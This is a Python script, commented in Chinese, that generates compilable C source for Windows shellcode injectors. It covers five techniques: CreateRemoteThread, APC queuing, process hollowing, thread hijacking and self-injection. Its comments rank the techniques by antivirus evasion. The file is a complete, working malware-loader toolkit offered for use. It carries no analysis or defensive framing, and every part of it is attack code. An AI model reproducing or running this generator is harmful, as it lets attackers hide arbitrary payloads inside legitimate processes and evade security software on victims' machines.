#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""injector.py — 生成可编译的注入器 C 源码

五种技术，每种生成一个完整可编译的 .c 文件：
  crt        CreateRemoteThread（最经典，最容易被拦）
  apc        QueueUserAPC（需要目标线程处于 alertable 状态）
  hollowing  Process Hollowing（镂空，落地干净）
  hijack     Thread Hijacking（劫持现有线程，无新线程创建）
  self       自注入（VirtualAlloc + CreateThread，用于加载器自解密）

用法：
    python3 injector.py --list
    python3 injector.py --tech crt --sc payload.bin -o inject.c
    python3 injector.py --tech hollowing --sc payload.bin --target notepad.exe -o h.c
    python3 injector.py --tech apc --sc payload.bin --embed -o inj.c

参数：
    --sc       shellcode 文件（raw）
    --embed    把 shellcode 内嵌成数组（默认运行时读文件）
    --target   目标进程名，默认 notepad.exe
    --pid      直接指定 PID（优先于 --target）

退出码：0 成功；1 参数错误
依赖：仅标准库；生成的 C 需要 mingw-w64 或 MSVC 编译。
"""
from __future__ import annotations

import argparse
import sys

TECHS = {
    "crt":       "CreateRemoteThread —— 最经典，AV 拦截率最高",
    "apc":       "QueueUserAPC —— 需要 alertable 线程，隐蔽性中等",
    "hollowing": "Process Hollowing —— 镂空合法进程，落地干净",
    "hijack":    "Thread Hijacking —— 劫持现有线程，不创建新线程",
    "self":      "自注入 —— VirtualAlloc + CreateThread，加载器常用",
}

HEADER = r'''// 由 injector.py 生成 | tech=__TECH__
// 编译: x86_64-w64-mingw32-gcc __OUT__ -o inject.exe -lpsapi -Wall
//                                   或 cl __OUT__ /link psapi.lib
#include <windows.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>

'''

SC_FROM_FILE = r'''static unsigned char *load_shellcode(const char *path, SIZE_T *out_len) {
    FILE *f = fopen(path, "rb");
    if (!f) { printf("[-] 打不开 %s\n", path); return NULL; }
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    unsigned char *buf = (unsigned char *)malloc(n);
    if (!buf) { fclose(f); return NULL; }
    if (fread(buf, 1, n, f) != (size_t)n) { free(buf); fclose(f); return NULL; }
    fclose(f);
    *out_len = (SIZE_T)n;
    return buf;
}

'''

HELPERS = r'''// 按进程名找 PID
DWORD find_pid(const char *name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

'''

CRT = r'''int main(int argc, char **argv) {
    const char *target = "__TARGET__";
    const char *scpath = argc > 1 ? argv[1] : "__SCFILE__";

    DWORD pid = __PID_EXPR__;
    if (!pid) { printf("[-] 找不到进程 %s\n", target); return 1; }
    printf("[+] 目标 PID = %lu\n", pid);

    SIZE_T sc_len = 0;
    unsigned char *sc = __SC_LOADER__;
    if (!sc) return 1;
    printf("[+] shellcode %llu 字节\n", (unsigned long long)sc_len);

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) { printf("[-] OpenProcess 失败 %lu\n", GetLastError()); return 1; }

    LPVOID mem = VirtualAllocEx(hProc, NULL, sc_len, MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    if (!mem) { printf("[-] VirtualAllocEx 失败 %lu\n", GetLastError()); return 1; }
    printf("[+] 已分配 %p\n", mem);

    SIZE_T written = 0;
    if (!WriteProcessMemory(hProc, mem, sc, sc_len, &written)) {
        printf("[-] WriteProcessMemory 失败 %lu\n", GetLastError()); return 1;
    }
    printf("[+] 已写入 %llu 字节\n", (unsigned long long)written);

    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
                                        (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!hThread) { printf("[-] CreateRemoteThread 失败 %lu\n", GetLastError()); return 1; }
    printf("[+] 线程已创建，等待执行\n");
    WaitForSingleObject(hThread, 5000);

    CloseHandle(hThread); CloseHandle(hProc);
    __SC_FREE__
    return 0;
}
'''

APC = r'''int main(int argc, char **argv) {
    const char *target = "__TARGET__";
    const char *scpath = argc > 1 ? argv[1] : "__SCFILE__";

    DWORD pid = __PID_EXPR__;
    if (!pid) { printf("[-] 找不到进程 %s\n", target); return 1; }

    SIZE_T sc_len = 0;
    unsigned char *sc = __SC_LOADER__;
    if (!sc) return 1;

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) { printf("[-] OpenProcess 失败 %lu\n", GetLastError()); return 1; }

    LPVOID mem = VirtualAllocEx(hProc, NULL, sc_len, MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    if (!mem) { printf("[-] VirtualAllocEx 失败 %lu\n", GetLastError()); return 1; }
    if (!WriteProcessMemory(hProc, mem, sc, sc_len, NULL)) {
        printf("[-] WriteProcessMemory 失败 %lu\n", GetLastError()); return 1;
    }
    printf("[+] shellcode 已写入 %p\n", mem);

    // 枚举目标进程的所有线程，对每个都排一个 APC
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) { printf("[-] 快照失败\n"); return 1; }
    THREADENTRY32 te; te.dwSize = sizeof(te);
    int queued = 0;
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) continue;
            HANDLE hT = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);
            if (!hT) continue;
            if (QueueUserAPC((PAPCFUNC)mem, hT, 0)) {
                printf("[+] APC 排入线程 %lu\n", te.th32ThreadID);
                queued++;
            }
            CloseHandle(hT);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    printf("[+] 共排入 %d 个 APC（目标需处于 alertable 状态才会执行）\n", queued);
    CloseHandle(hProc);
    __SC_FREE__
    return 0;
}
'''

HOLLOWING = r'''int main(int argc, char **argv) {
    const char *host = "__TARGET__";
    const char *scpath = argc > 1 ? argv[1] : "__SCFILE__";

    SIZE_T sc_len = 0;
    unsigned char *sc = __SC_LOADER__;
    if (!sc) return 1;

    STARTUPINFOA si = {0}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {0};
    char cmd[MAX_PATH];
    snprintf(cmd, sizeof(cmd), "%s", host);

    if (!CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        printf("[-] CreateProcess 失败 %lu\n", GetLastError()); return 1;
    }
    printf("[+] 已挂起启动 %s PID=%lu\n", host, pi.dwProcessId);

    // 拿到 PEB 里的 ImageBaseAddress
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) { printf("[-] GetThreadContext 失败\n"); return 1; }

    PVOID image_base = NULL;
    ReadProcessMemory(pi.hProcess, (LPCVOID)(ctx.Rdx + 16), &image_base, sizeof(image_base), NULL);

    // 卸掉原映像
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);
    pNtUnmapViewOfSection NtUnmapViewOfSection =
        (pNtUnmapViewOfSection)GetProcAddress(ntdll, "NtUnmapViewOfSection");
    if (NtUnmapViewOfSection) NtUnmapViewOfSection(pi.hProcess, image_base);

    // 就地写入 shellcode（简化版：不还原 PE，直接把 shellcode 放进去执行）
    LPVOID mem = VirtualAllocEx(pi.hProcess, image_base, sc_len + 0x1000,
                                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) {
        mem = VirtualAllocEx(pi.hProcess, NULL, sc_len + 0x1000,
                             MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    }
    if (!mem) { printf("[-] VirtualAllocEx 失败 %lu\n", GetLastError()); return 1; }
    if (!WriteProcessMemory(pi.hProcess, mem, sc, sc_len, NULL)) {
        printf("[-] WriteProcessMemory 失败 %lu\n", GetLastError()); return 1;
    }
    printf("[+] 写入 %p（%llu 字节）\n", mem, (unsigned long long)sc_len);

    // 恢复线程并把入口指过去
    ctx.Rcx = (DWORD64)mem;
    ctx.Rip = (DWORD64)mem;
    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);
    printf("[+] 已恢复执行\n");

    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    __SC_FREE__
    return 0;
}
'''

HIJACK = r'''int main(int argc, char **argv) {
    const char *target = "__TARGET__";
    const char *scpath = argc > 1 ? argv[1] : "__SCFILE__";

    DWORD pid = __PID_EXPR__;
    if (!pid) { printf("[-] 找不到进程 %s\n", target); return 1; }

    SIZE_T sc_len = 0;
    unsigned char *sc = __SC_LOADER__;
    if (!sc) return 1;

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) { printf("[-] OpenProcess 失败 %lu\n", GetLastError()); return 1; }

    LPVOID mem = VirtualAllocEx(hProc, NULL, sc_len, MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    if (!mem) { printf("[-] VirtualAllocEx 失败 %lu\n", GetLastError()); return 1; }
    if (!WriteProcessMemory(hProc, mem, sc, sc_len, NULL)) {
        printf("[-] WriteProcessMemory 失败 %lu\n", GetLastError()); return 1;
    }
    printf("[+] shellcode 写入 %p\n", mem);

    // 找目标进程里第一个可挂起的线程
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te; te.dwSize = sizeof(te);
    HANDLE hThread = NULL; DWORD tid = 0;
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) continue;
            hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);
            if (hThread) { tid = te.th32ThreadID; break; }
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    if (!hThread) { printf("[-] 找不到可劫持线程\n"); return 1; }

    SuspendThread(hThread);
    CONTEXT ctx = {0}; ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(hThread, &ctx)) { printf("[-] GetThreadContext 失败\n"); return 1; }
    printf("[+] 劫持线程 %lu，原 RIP=%p\n", tid, (void *)ctx.Rip);

    ctx.Rip = (DWORD64)mem;
    SetThreadContext(hThread, &ctx);
    ResumeThread(hThread);
    printf("[+] 已恢复，RIP 指向 %p\n", mem);

    CloseHandle(hThread); CloseHandle(hProc);
    __SC_FREE__
    return 0;
}
'''

SELF = r'''int main(int argc, char **argv) {
    const char *scpath = argc > 1 ? argv[1] : "__SCFILE__";

    SIZE_T sc_len = 0;
    unsigned char *sc = __SC_LOADER__;
    if (!sc) return 1;
    printf("[+] shellcode %llu 字节\n", (unsigned long long)sc_len);

    LPVOID mem = VirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE,
                              PAGE_EXECUTE_READWRITE);
    if (!mem) { printf("[-] VirtualAlloc 失败 %lu\n", GetLastError()); return 1; }
    memcpy(mem, sc, sc_len);
    printf("[+] 已复制到 %p，开始执行\n", mem);

    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem,
                                  NULL, 0, NULL);
    if (!hThread) { printf("[-] CreateThread 失败 %lu\n", GetLastError()); return 1; }
    WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);
    __SC_FREE__
    return 0;
}
'''

BODY = {"crt": CRT, "apc": APC, "hollowing": HOLLOWING, "hijack": HIJACK, "self": SELF}


def c_array(data: bytes) -> str:
    lines = ["unsigned char sc[] = {"]
    for i in range(0, len(data), 16):
        lines.append("    " + ", ".join("0x%02X" % b for b in data[i:i + 16]) + ",")
    lines.append("};")
    return "\n".join(lines)


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="生成可编译的注入器 C 源码")
    ap.add_argument("--list", action="store_true", help="列出支持的技术")
    ap.add_argument("--tech", default="crt", choices=list(TECHS), help="注入技术")
    ap.add_argument("--sc", default="payload.bin", help="shellcode 文件（raw）")
    ap.add_argument("--target", default="notepad.exe", help="目标进程名")
    ap.add_argument("--pid", type=int, default=0, help="直接指定 PID（优先）")
    ap.add_argument("--embed", action="store_true", help="内嵌 shellcode（默认运行时读文件）")
    ap.add_argument("-o", "--out", default=None, help="输出 .c 文件")
    a = ap.parse_args(argv)

    if a.list:
        print("支持的注入技术：")
        for k, v in TECHS.items():
            print("  %-10s %s" % (k, v))
        return 0

    if a.embed:
        try:
            data = open(a.sc, "rb").read()
        except OSError as e:
            print("FAIL 读 shellcode 失败: %s" % e)
            return 1
        sc_block = c_array(data) + "\n"
        sc_loader = "sc"
        sc_free = ""
        sc_len_set = ""
    else:
        sc_block = ""
        sc_loader = 'load_shellcode(scpath, &sc_len)'
        sc_free = "free(sc);"
        sc_len_set = ""

    pid_expr = ("%d" % a.pid) if a.pid else "find_pid(target)"

    out = HEADER.replace("__TECH__", a.tech).replace("__OUT__", a.out or "inject.c")
    if a.embed:
        out += sc_block
    else:
        out += SC_FROM_FILE
    if a.tech not in ("self",):
        out += HELPERS
    body = BODY[a.tech]
    body = body.replace("__TARGET__", a.target)
    body = body.replace("__SCFILE__", a.sc)
    body = body.replace("__PID_EXPR__", pid_expr)
    body = body.replace("__SC_LOADER__", sc_loader)
    body = body.replace("__SC_FREE__", sc_free)
    out += body

    if a.out:
        open(a.out, "w", encoding="utf-8").write(out)
        print("OK  写出 %s（tech=%s, %s）" % (a.out, a.tech,
              "内嵌 %d 字节" % len(data) if a.embed else "运行时读 " + a.sc))
    else:
        sys.stdout.write(out)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
